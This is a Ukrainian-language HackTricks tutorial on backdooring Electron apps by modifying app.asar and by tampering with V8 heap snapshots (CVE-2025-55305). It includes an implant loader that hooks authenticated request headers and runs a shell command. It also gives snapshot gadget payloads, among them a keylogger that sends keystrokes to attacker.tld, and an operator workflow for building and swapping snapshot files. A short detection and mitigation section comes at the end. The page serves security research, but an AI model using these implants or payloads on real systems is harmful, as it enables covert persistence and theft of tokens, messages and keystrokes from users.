# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Локальне впровадження коду в Electron і підміна знімка стану

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Локальне впровадження коду в Electron

Якщо ви можете змінювати або інструментувати локально встановлену програму Electron, можливо, вам вдасться змусити її виконувати довільний JavaScript. Див.:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Про налагодження через локальний інспектор Node або інтерфейс налагодження Chromium DevTools див. [Зловживання інспектором Node/налагодженням CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Після експлуатації: імпланти в ASAR/головний процес

Якщо ви отримали **доступ на запис** до каталогу ресурсів програми Electron, практичним способом закріпитися після експлуатації є **внести зміни до `app.asar`** (або до завантажуваного ним JS-файлу точки входу) й дочекатися, поки користувач перезапустить програму. На відміну від XSS лише в рендерері, код, завантажений у **головному процесі** , виконується в **середовищі виконання Node.js** програми, тож зазвичай може отримати доступ до **файлової системи**, запускати команди, перехоплювати API Electron, і перевіряти автентифікований стан програми.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Типовий робочий процес:

1. Розпакуйте `app.asar` і визначте фактичний файл запуску за `package.json` (`main`) або наявною логікою запуску.
2. Додайте невеликий завантажувач у **головний процес** (або хук preload/головного процесу) і запакуйте архів знову.
3. Дочекайтеся повторного запуску програми й використайте імплант, щоб зібрати дані під час виконання після того, як користувач розблокує або автентифікується в настільній програмі.

Приклад мінімальної модифікації завантажувача:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Практичні наслідки:

- **Крадіжка даних довіреного клієнта**: щойно настільна програма розшифрує або завантажить дані для користувача, імплант зможе прочитати їх під час виконання. Саме тому **клієнти обміну повідомленнями з наскрізним шифруванням** (Signal/Slack/Mattermost) і **сховища/менеджери секретів** залишаються привабливими цілями на рівні кінцевого пристрою.
- **Зловживання сеансами/токенами**: імпланти Electron можуть викрадати файли cookie програми, токени bearer, заголовки запитів, файли робочого простору або облікові дані репозиторію, доступні запущеному клієнту (наприклад, через автентифіковані розширення VS Code або інтеграції з Git).
- **Перехід до дій у контексті жертви**: модифікована програма може проксувати запити через робочу станцію жертви, використовуючи IP-адресу жертви, TLS-відбиток і сеанс програми, а не лише викрадати необроблені токени.

> [!NOTE]
> Якщо цільова програма використовує **перевірку цілісності ASAR** / **OnlyLoadAppFromAsar** або захищені **запобіжники** Electron, може знадобитися інший локальний спосіб завантаження коду (наприклад, зловживання запобіжниками або підміна знімка стану). Докладніше про інші варіанти локального впровадження імпланта й запобіжники див. на сторінці про впровадження коду для macOS.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Локальне встановлення бекдора через підміну знімка купи V8 (Electron/Chromium) — CVE-2025-55305

Програми на основі Electron і Chromium під час запуску десеріалізують попередньо створений знімок купи V8 (`v8_context_snapshot.bin`, а за потреби й `browser_v8_context_snapshot.bin`), щоб ініціалізувати кожен ізолят V8 (головний процес, preload, рендерер). Історично запобіжники цілісності Electron не вважали ці знімки виконуваним вмістом, тому вони не підпадали ані під забезпечення цілісності на основі запобіжників, ані під перевірки підпису коду операційною системою. У результаті заміна знімка в інсталяції, доступній користувачеві для запису, забезпечувала приховане й постійне виконання коду всередині програми без зміни підписаних двійкових файлів або ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Основні положення

- Прогалина в перевірці цілісності: `EnableEmbeddedAsarIntegrityValidation` і `OnlyLoadAppFromAsar` перевіряють JavaScript програми всередині ASAR, але не охоплювали знімки купи V8 (CVE-2025-55305). Chromium так само не перевіряє цілісність знімків.<sup>[[3]](#references)[[4]](#references)</sup>
- Передумови атаки: можливість запису локальних файлів у каталог інсталяції програми. Це поширене явище в системах, де програми Electron або браузери Chromium встановлено в каталоги, доступні для запису користувачам (наприклад, %AppData%\Local у Windows; /Applications із певними застереженнями в macOS).
- Наслідок: надійне виконання JavaScript-коду зловмисника в будь-якому ізоляті через підміну часто використовуваної вбудованої функції («гаджета»), що дає змогу забезпечити постійний доступ і обійти перевірку підпису коду.
- Уражена поверхня: програми Electron (навіть із увімкненими запобіжниками) і браузери на основі Chromium, які завантажують знімки з розташувань, доступних для запису користувачам.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Створення шкідливого знімка без збирання Chromium

- Скористайтеся попередньо зібраним пакетом `electron-mksnapshot`, щоб скомпілювати корисне навантаження JS у знімок і перезаписати `v8_context_snapshot.bin` програми.<sup>[[5]](#references)[[6]](#references)</sup>

Мінімальне корисне навантаження, яке викликає виняток під час виклику `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Маршрутизація корисного навантаження з урахуванням ізолятів (виконання різного коду в головному процесі та процесі рендерингу)

- Виявлення головного процесу: у його ізоляті присутні глобальні змінні, доступні лише в Node.js, як-от `process.pid`, `process.binding()` або `process.dlopen`.
- Виявлення браузера/процесу рендерингу: під час виконання в контексті документа доступні глобальні змінні, властиві лише браузеру, як-от `alert`.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Приклад гаджета, який одноразово перевіряє можливості Node.js у головному процесі

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC крадіжки даних у контексті процесу рендерингу/браузера (наприклад, Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Порядок дій оператора

1) Створіть `payload.js`, який підміняє поширену вбудовану функцію (наприклад, `Array.isArray`) і, за потреби, обирає код залежно від ізолята.
2) Зберіть знімок без вихідного коду Chromium, використовуючи основну версію `electron-mksnapshot`, що відповідає основній версії цільового Electron:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Перезапишіть файл(и) знімка цільової програми відповідно до налаштування запобіжника:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (використовується неосновними процесами, а також головним процесом, якщо не ввімкнено запобіжник окремого знімка браузера)
   - `browser_v8_context_snapshot.bin` (використовується головним процесом, коли ввімкнено `LoadBrowserProcessSpecificV8Snapshot`)
4) Запустіть програму; гаджет виконується щоразу, коли використовується вибрана вбудована функція.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Примітки та зауваження

- Обхід перевірки цілісності/підпису: під час перевірок підпису коду файли знімків не вважаються виконуваними файлами, а історично не охоплювалися запобіжниками Electron або засобами контролю цілісності Chromium.
- Постійний доступ: заміна знімка в каталозі інсталяції, доступному для запису користувачам, зазвичай зберігається після перезапуску програми й виглядає як підписана легітимна програма.
- Браузери Chromium: та сама концепція втручання стосується Chrome і його похідних, установлених у розташуваннях, доступних для запису користувачам. У Chrome є й інші засоби захисту цілісності, але атаки з фізичним локальним доступом прямо виключено з його моделі загроз.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Виявлення та пом’якшення ризиків

- Розглядайте знімки як виконуваний вміст і включайте їх до перевірок цілісності (виправлення CVE-2025-55305).
- Надавайте перевагу місцям встановлення, доступним для запису лише адміністраторам; створюйте базові контрольні суми та відстежуйте їх для `v8_context_snapshot.bin` і `browser_v8_context_snapshot.bin`.
- Виявляйте підміну вбудованих компонентів на ранньому етапі виконання та неочікувані зміни знімків; надсилайте сповіщення, якщо десеріалізовані знімки не відповідають очікуваним значенням.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [JS-Tap v3: постексплуатація кінцевих точок за допомогою JavaScript-імплантів](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Як обійти перевірки цілісності коду та локально вбудувати бекдор у Signal, 1Password, Slack та інші програми](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Запобіжники Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Перевірка цілісності ASAR в Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Користувацькі стартові знімки V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: вимкнення завантаження непідписаного коду (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Поширені запитання про безпеку Chrome: фізичні локальні атаки поза межами охоплення](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
